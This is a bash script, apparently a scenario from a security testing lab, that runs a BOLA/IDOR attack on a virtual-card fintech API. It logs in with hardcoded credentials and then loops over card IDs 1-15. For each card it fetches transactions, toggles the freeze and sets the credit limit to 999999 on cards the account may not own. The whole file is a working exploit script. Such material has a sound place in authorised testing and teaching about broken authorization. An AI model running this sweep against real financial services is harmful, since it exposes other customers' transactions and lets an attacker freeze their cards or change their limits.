#!/usr/bin/env bash
# BOLA/IDOR against the virtual-card fintech API (distinct target/endpoint family from
# the existing BOLA-IDOR scenario, which targets check_balance). Creates a card as the
# authenticated user, then probes a sweep of card IDs -- including ones not owned by
# this account -- against read, freeze-toggle, and credit-limit-update actions.
TARGET=${1:-192.0.2.141}
echo "[BOLA-VirtualCards] Getting auth token..."
TOKEN=$(curl -s -X POST http://$TARGET:8083/login -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

echo "[BOLA-VirtualCards] Creating own card for reference..."
curl -s --max-time 10 -X POST "http://$TARGET:8083/api/virtual-cards/create" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"card_name":"probe-card"}' | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2

echo "[BOLA-VirtualCards] Listing own cards..."
curl -s --max-time 10 "http://$TARGET:8083/api/virtual-cards" \
  -H "Authorization: Bearer $TOKEN" | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2

echo "[BOLA-VirtualCards] Sweeping card IDs 1-15 for cross-account access..."
for id in $(seq 1 15); do
  curl -s --max-time 8 "http://$TARGET:8083/api/virtual-cards/$id/transactions" \
    -H "Authorization: Bearer $TOKEN" -o /dev/null -w "card $id transactions -> %{http_code}\n"
  curl -s --max-time 8 -X POST "http://$TARGET:8083/api/virtual-cards/$id/toggle-freeze" \
    -H "Authorization: Bearer $TOKEN" -o /dev/null -w "card $id toggle-freeze -> %{http_code}\n"
  curl -s --max-time 8 -X POST "http://$TARGET:8083/api/virtual-cards/$id/update-limit" \
    -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
    -d '{"new_limit":999999}' -o /dev/null -w "card $id update-limit -> %{http_code}\n"
done
